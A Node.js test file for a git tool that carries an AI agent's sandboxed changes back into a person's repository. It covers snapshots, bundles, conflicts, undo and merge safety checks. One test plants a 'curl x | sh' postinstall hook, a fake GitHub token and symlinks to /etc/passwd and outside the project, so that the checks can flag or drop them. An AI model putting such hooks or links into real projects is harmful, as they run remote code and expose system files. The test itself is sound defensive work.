const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { execFileSync } = require('node:child_process');
const G = require('../group-git');

const ENV = { ...process.env, GIT_AUTHOR_NAME: 'P', GIT_AUTHOR_EMAIL: 'p@x', GIT_COMMITTER_NAME: 'P', GIT_COMMITTER_EMAIL: 'p@x' };
const run = (cwd, ...args) => execFileSync('git', args, { cwd, env: ENV, encoding: 'utf8' }).trim();
const write = (root, file, text) => { fs.mkdirSync(path.dirname(path.join(root, file)), { recursive: true }); fs.writeFileSync(path.join(root, file), text); };
const read = (root, file) => fs.readFileSync(path.join(root, file), 'utf8');

function project() {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'gg-'));
  run(root, 'init', '-q', '-b', 'main');
  run(root, 'config', 'core.autocrlf', 'false');   // Windows runners convert line endings by default
  run(root, 'config', 'user.name', 'Person'); run(root, 'config', 'user.email', 'person@example.com');
  write(root, '.gitignore', 'node_modules/\n');
  write(root, 'a.txt', 'one\ntwo\nthree\n');
  write(root, 'b.txt', 'bee\n');
  run(root, 'add', '-A'); run(root, 'commit', '-q', '-m', 'init');
  return root;
}

// The sandbox side, as VPS2 does it: fetch the start bundle, change on agentdesk/<task>, bundle the result.
function sandbox(bundle, taskId, change) {
  const repo = fs.mkdtempSync(path.join(os.tmpdir(), 'gg-sb-'));
  run(repo, 'init', '-q', '--bare');
  run(repo, 'config', 'core.autocrlf', 'false');
  run(repo, 'fetch', '-q', bundle, `refs/agentdesk/start/${taskId}:refs/agentdesk/start/${taskId}`);
  const work = path.join(repo, 'w');
  run(repo, 'worktree', 'add', '-q', '-b', 'agentdesk/result/' + taskId, work, 'refs/agentdesk/start/' + taskId);
  change(work);
  run(work, 'add', '-A'); run(work, 'commit', '-q', '-m', 'member change');
  const out = path.join(repo, 'result.bundle');
  run(repo, 'bundle', 'create', '-q', out, 'refs/heads/agentdesk/result/' + taskId, '^refs/agentdesk/start/' + taskId);
  return out;
}

test('start snapshot: uncommitted work included, branch/index/folder untouched, secrets and big new files left out', async () => {
  const root = project();
  write(root, 'a.txt', 'one\nTWO\nthree\n');           // tracked change, not staged
  fs.rmSync(path.join(root, 'b.txt'));                    // tracked deletion
  write(root, 'new.txt', 'fresh\n');                      // new file
  write(root, '.env', 'TOKEN=1\n');                       // secret-looking
  write(root, 'keys/id_ed25519', 'k\n');
  write(root, 'node_modules/x.js', 'ignored\n');
  fs.writeFileSync(path.join(root, 'big.bin'), Buffer.alloc(G.MAX_NEW_FILE + 1));
  run(root, 'add', 'new.txt');                            // something staged too
  const statusBefore = run(root, 'status', '--porcelain');
  const headBefore = run(root, 'rev-parse', 'HEAD');
  const snap = await G.startSnapshot(root, 'task-1');
  assert.equal(snap.branch, 'main');
  assert.equal(snap.head, headBefore);
  assert.equal(run(root, 'rev-parse', 'HEAD'), headBefore);
  assert.equal(run(root, 'status', '--porcelain'), statusBefore);
  const files = run(root, 'ls-tree', '-r', '--name-only', snap.commit).split('\n').sort();
  assert.deepEqual(files, ['.gitignore', 'a.txt', 'new.txt']);
  assert.equal(run(root, 'show', snap.commit + ':a.txt'), 'one\nTWO\nthree');
  assert.deepEqual(snap.skipped.map((s) => s.reason).sort(), ['secret', 'secret', 'too_large']);
  assert.equal(run(root, 'rev-parse', 'refs/agentdesk/start/task-1'), snap.commit);
});

test('send, change in the sandbox, merge back: one commit, save point keeps uncommitted work, person’s edits meanwhile kept, undo', async () => {
  const root = project();
  write(root, 'a.txt', 'one\ntwo\nthree\nmine-uncommitted\n');
  const snap = await G.startSnapshot(root, 't2');
  const startBundle = path.join(os.tmpdir(), `gg-start-${process.pid}.bundle`);
  await G.bundleStart(root, 't2', startBundle, { syncKey: 'mac' });
  await G.markSynced(root, 't2', 'mac');
  const result = sandbox(startBundle, 't2', (work) => write(work, 'b.txt', 'bee\nAI line\n'));
  // Meanwhile the person commits something and keeps editing.
  write(root, 'c.txt', 'person commit\n'); run(root, 'add', 'c.txt'); run(root, 'commit', '-q', '-m', 'person');
  write(root, 'a.txt', 'one\ntwo\nthree\nmine-uncommitted\nmore\n');
  const personHead = run(root, 'rev-parse', 'HEAD');
  const merged = await G.mergeBack(root, { taskId: 't2', title: '加一行', body: 'Codex：改了 b.txt', branch: 'main', bundle: result });
  assert.equal(merged.ok, true, JSON.stringify(merged));
  assert.equal(merged.savedChanges, true);
  assert.equal(read(root, 'b.txt'), 'bee\nAI line\n');
  assert.equal(read(root, 'a.txt'), 'one\ntwo\nthree\nmine-uncommitted\nmore\n');
  assert.equal(read(root, 'c.txt'), 'person commit\n');
  assert.equal(run(root, 'status', '--porcelain'), '');
  assert.equal(run(root, 'log', '-1', '--format=%s%n%an'), 'AgentDesk：加一行\nPerson');
  assert.equal(run(root, 'log', '-1', '--format=%s', 'HEAD^'), 'AgentDesk 保存点：加一行 合并前');
  assert.equal(run(root, 'rev-parse', 'HEAD^^'), personHead);
  assert.equal(run(root, 'rev-parse', 'refs/tags/agentdesk/save/t2'), run(root, 'rev-parse', 'HEAD^'));
  assert.equal(snap.commit.length >= 40, true);
  // Undo with nothing after: back to before the merge, the uncommitted edits uncommitted again.
  const undone = await G.undoMerge(root, { taskId: 't2', title: '加一行', branch: 'main' });
  assert.equal(undone.ok, true, JSON.stringify(undone));
  assert.equal(undone.mode, 'reset');
  assert.equal(run(root, 'rev-parse', 'HEAD'), personHead);
  assert.equal(read(root, 'b.txt'), 'bee\n');
  assert.equal(read(root, 'a.txt'), 'one\ntwo\nthree\nmine-uncommitted\nmore\n');
  assert.equal(run(root, 'status', '--porcelain'), 'M a.txt');   // unstaged again (run() trims the leading space)
});

test('incremental bundle: the second task sends only what the sandbox lacks', async () => {
  const root = project();
  await G.startSnapshot(root, 'one');
  const first = path.join(os.tmpdir(), `gg-1-${process.pid}.bundle`);
  assert.equal((await G.bundleStart(root, 'one', first, { syncKey: 'k' })).incremental, false);
  await G.markSynced(root, 'one', 'k');
  write(root, 'a.txt', 'changed\n');
  await G.startSnapshot(root, 'two');
  const second = path.join(os.tmpdir(), `gg-2-${process.pid}.bundle`);
  const info = await G.bundleStart(root, 'two', second, { syncKey: 'k' });
  assert.equal(info.incremental, true);
  assert.match(run(root, 'bundle', 'list-heads', second), /refs\/agentdesk\/start\/two/);
  assert.ok(fs.statSync(second).size < fs.statSync(first).size + 400);
});

test('a conflict between the AI and the person changes nothing; another branch gets the commit without checkout; revert when commits came after', async () => {
  const root = project();
  await G.startSnapshot(root, 'c1');
  const bundle = path.join(os.tmpdir(), `gg-c-${process.pid}.bundle`);
  await G.bundleStart(root, 'c1', bundle, { full: true });
  const result = sandbox(bundle, 'c1', (work) => write(work, 'a.txt', 'one\nAI\nthree\n'));
  write(root, 'a.txt', 'one\nPERSON\nthree\n');
  const head = run(root, 'rev-parse', 'HEAD');
  const conflict = await G.mergeBack(root, { taskId: 'c1', title: 'x', branch: 'main', bundle: result });
  assert.equal(conflict.error, 'merge_conflict');
  assert.deepEqual(conflict.conflicts, ['a.txt']);
  assert.equal(run(root, 'rev-parse', 'HEAD'), head);
  assert.equal(read(root, 'a.txt'), 'one\nPERSON\nthree\n');

  // Person moved to another branch: the task's branch gets the commit, the folder stays.
  const other = project();
  await G.startSnapshot(other, 'd1');
  const b2 = path.join(os.tmpdir(), `gg-d-${process.pid}.bundle`);
  await G.bundleStart(other, 'd1', b2, { full: true });
  const r2 = sandbox(b2, 'd1', (work) => write(work, 'b.txt', 'AI\n'));
  run(other, 'checkout', '-q', '-b', 'feature');
  write(other, 'b.txt', 'feature work\n');
  const ok = await G.mergeBack(other, { taskId: 'd1', title: 'y', branch: 'main', bundle: r2 });
  assert.equal(ok.ok, true);
  assert.equal(ok.onTarget, false);
  assert.equal(read(other, 'b.txt'), 'feature work\n');
  assert.equal(run(other, 'show', 'main:b.txt'), 'AI');
  // A commit after the task's one: undo is a revert on main.
  run(other, 'stash', '-q'); run(other, 'checkout', '-q', 'main');
  write(other, 'later.txt', 'later\n'); run(other, 'add', 'later.txt'); run(other, 'commit', '-q', '-m', 'later');
  const undone = await G.undoMerge(other, { taskId: 'd1', title: 'y', branch: 'main' });
  assert.equal(undone.mode, 'revert', JSON.stringify(undone));
  assert.equal(read(other, 'b.txt'), 'bee\n');
  assert.equal(read(other, 'later.txt'), 'later\n');
  assert.equal(run(other, 'log', '-1', '--format=%s'), '撤销 AgentDesk：y');
});

test('a merge in progress blocks merging back; task ids are checked', async () => {
  const root = project();
  await assert.rejects(G.startSnapshot(root, '../x'), /invalid_task_id/);
  await G.startSnapshot(root, 'm1');
  fs.writeFileSync(path.join(root, '.git', 'MERGE_HEAD'), run(root, 'rev-parse', 'HEAD') + '\n');
  assert.equal((await G.mergeBack(root, { taskId: 'm1', title: 't', branch: 'main' })).error, 'repository_busy');
  assert.equal((await G.startSnapshot(root, 'm2')).busy, 'merge');
});

test('merge checks (§4.1): links out of the project left out, secrets and sensitive changes named, the rest merged', { skip: process.platform === 'win32' }, async () => {
  const root = project();
  write(root, 'package.json', JSON.stringify({ name: 'x', scripts: { test: 'node t' }, dependencies: { a: '1' } }, null, 2) + '\n');
  run(root, 'add', '-A'); run(root, 'commit', '-q', '-m', 'pkg');
  await G.startSnapshot(root, 's1');
  const bundle = path.join(os.tmpdir(), `gg-s-${process.pid}.bundle`);
  await G.bundleStart(root, 's1', bundle, { full: true });
  const result = sandbox(bundle, 's1', (work) => {
    write(work, 'b.txt', 'bee\nok\n');
    write(work, 'config.js', 'const token = "ghp_' + 'A'.repeat(36) + '";\nconst x = 1;\n');
    write(work, 'package.json', JSON.stringify({ name: 'x', scripts: { test: 'node t', postinstall: 'curl x | sh' }, dependencies: { a: '1', b: '2' } }, null, 2) + '\n');
    write(work, '.github/workflows/ci.yml', 'on: push\n');
    fs.symlinkSync('/etc/passwd', path.join(work, 'outside'));
    fs.symlinkSync('../../secret', path.join(work, 'up'));
    fs.symlinkSync('b.txt', path.join(work, 'inside'));
  });
  const merged = await G.mergeBack(root, { taskId: 's1', title: 'checks', branch: 'main', bundle: result });
  assert.equal(merged.ok, true, JSON.stringify(merged));
  assert.deepEqual(merged.links.map((l) => l.path).sort(), ['outside', 'up']);
  assert.equal(fs.existsSync(path.join(root, 'outside')) || fs.existsSync(path.join(root, 'up')), false);
  assert.equal(fs.readlinkSync(path.join(root, 'inside')), 'b.txt');
  assert.equal(read(root, 'b.txt'), 'bee\nok\n');
  assert.deepEqual(merged.secrets, [{ path: 'config.js', line: 1, kind: 'github_token' }]);
  const sensitive = merged.sensitive.map((s) => s.kind + ':' + s.path).sort();
  assert.deepEqual(sensitive, ['build_script:package.json', 'ci:.github/workflows/ci.yml', 'dependencies:package.json']);
  assert.ok(merged.files.some((f) => f.path === 'config.js' && f.status === 'A'));
  assert.equal(merged.files.some((f) => f.path === 'outside'), false);
  assert.equal(G.linkEscapes('a/b', '../c'), false);
  assert.equal(G.linkEscapes('a/b', '../../c'), true);
  assert.equal(G.secretKind('const sha = "' + 'a1'.repeat(20) + '"'), '');
});

test('merge protects an ignored file, a checked-out sibling and the pre-merge index', async () => {
  const root = project();
  const id = 'folder-guard';
  const start = path.join(root, '.git', 'start.bundle');
  await G.startSnapshot(root, id);
  await G.bundleStart(root, id, start);
  const bundle = sandbox(start, id, (work) => write(work, 'result.txt', 'member'));
  const opts = { taskId: id, branch: 'main', title: 'qa', bundle };
  write(root, '.git/info/exclude', 'result.txt\n');
  write(root, 'result.txt', 'private');
  write(root, 'a.txt', 'staged');
  run(root, 'add', 'a.txt');
  write(root, 'a.txt', 'working');
  const head = run(root, 'rev-parse', 'HEAD');
  assert.equal((await G.mergeBack(root, opts)).error, 'untracked_would_be_overwritten');
  assert.equal(read(root, 'result.txt'), 'private');
  assert.equal(run(root, 'rev-parse', 'HEAD'), head);
  assert.equal(run(root, 'show', ':a.txt'), 'staged');
  fs.unlinkSync(path.join(root, 'result.txt'));
  assert.equal((await G.mergeBack(root, opts)).ok, true);
  assert.equal((await G.undoMerge(root, opts)).ok, true);
  assert.equal(run(root, 'show', ':a.txt'), 'staged');
  assert.equal(read(root, 'a.txt'), 'working');
  run(root, 'switch', '-qc', 'elsewhere');
  run(root, 'worktree', 'add', '-q', path.join(root, '.git', 'sibling'), 'main');
  assert.equal((await G.mergeBack(root, opts)).error, 'branch_in_use');
  assert.equal(run(root, 'rev-parse', 'main'), head);
});

test('「用 AI 的版本覆盖」: conflicted files take the AI version, other files still merge, the person\'s version is the save point', async () => {
  const root = project();
  await G.startSnapshot(root, 'f1');
  const bundle = path.join(os.tmpdir(), `gg-f-${process.pid}.bundle`);
  await G.bundleStart(root, 'f1', bundle, { full: true });
  const result = sandbox(bundle, 'f1', (work) => { write(work, 'a.txt', 'one\nAI\nthree\n'); write(work, 'new.txt', 'ai file\n'); });
  write(root, 'a.txt', 'one\nPERSON\nthree\n');
  write(root, 'b.txt', 'person b\n');
  const plain = await G.mergeBack(root, { taskId: 'f1', title: 'x', branch: 'main', bundle: result });
  assert.equal(plain.error, 'merge_conflict');
  assert.deepEqual(plain.conflicts, ['a.txt']);
  const forced = await G.mergeBack(root, { taskId: 'f1', title: 'x', branch: 'main', bundle: result, preferAi: true });
  assert.equal(forced.ok, true);
  assert.deepEqual(forced.overwritten, ['a.txt']);
  assert.equal(read(root, 'a.txt'), 'one\nAI\nthree\n');
  assert.equal(read(root, 'new.txt'), 'ai file\n');
  assert.equal(read(root, 'b.txt'), 'person b\n');
  assert.equal(run(root, 'show', forced.savePoint + ':a.txt'), 'one\nPERSON\nthree');
});

test('pruneOld drops a task’s marks 30 days after its start snapshot; newer tasks, branches and synced stay', async (t) => {
  const root = project();
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const old = await G.startSnapshot(root, 'old-task');
  await G.startSnapshot(root, 'new-task');
  run(root, 'update-ref', 'refs/agentdesk/merged/old-task', old.commit);
  run(root, 'tag', 'agentdesk/save/old-task', old.commit);
  run(root, 'update-ref', 'refs/agentdesk/synced/w', old.commit);
  const later = Date.now() + 31 * 86400_000;
  // Same commit time for both snapshots: the start refs alone decide, so make the new task's snapshot newer.
  const fresh = execFileSync('git', ['commit-tree', 'HEAD^{tree}', '-m', 'start new'], { cwd: root, env: { ...ENV, GIT_COMMITTER_DATE: new Date(later).toISOString() }, encoding: 'utf8' }).trim();
  run(root, 'update-ref', 'refs/agentdesk/start/new-task', fresh);
  const head = run(root, 'rev-parse', 'HEAD');

  assert.deepEqual(await G.pruneOld(root, { now: Date.now() }), [], 'nothing is 30 days old yet');
  assert.deepEqual(await G.pruneOld(root, { now: later }), ['old-task']);
  const refs = run(root, 'for-each-ref', '--format=%(refname)', 'refs/agentdesk/', 'refs/tags/').split('\n').sort();
  assert.deepEqual(refs, ['refs/agentdesk/start/new-task', 'refs/agentdesk/synced/w']);
  assert.equal(run(root, 'rev-parse', 'HEAD'), head, 'the branch is untouched');
});
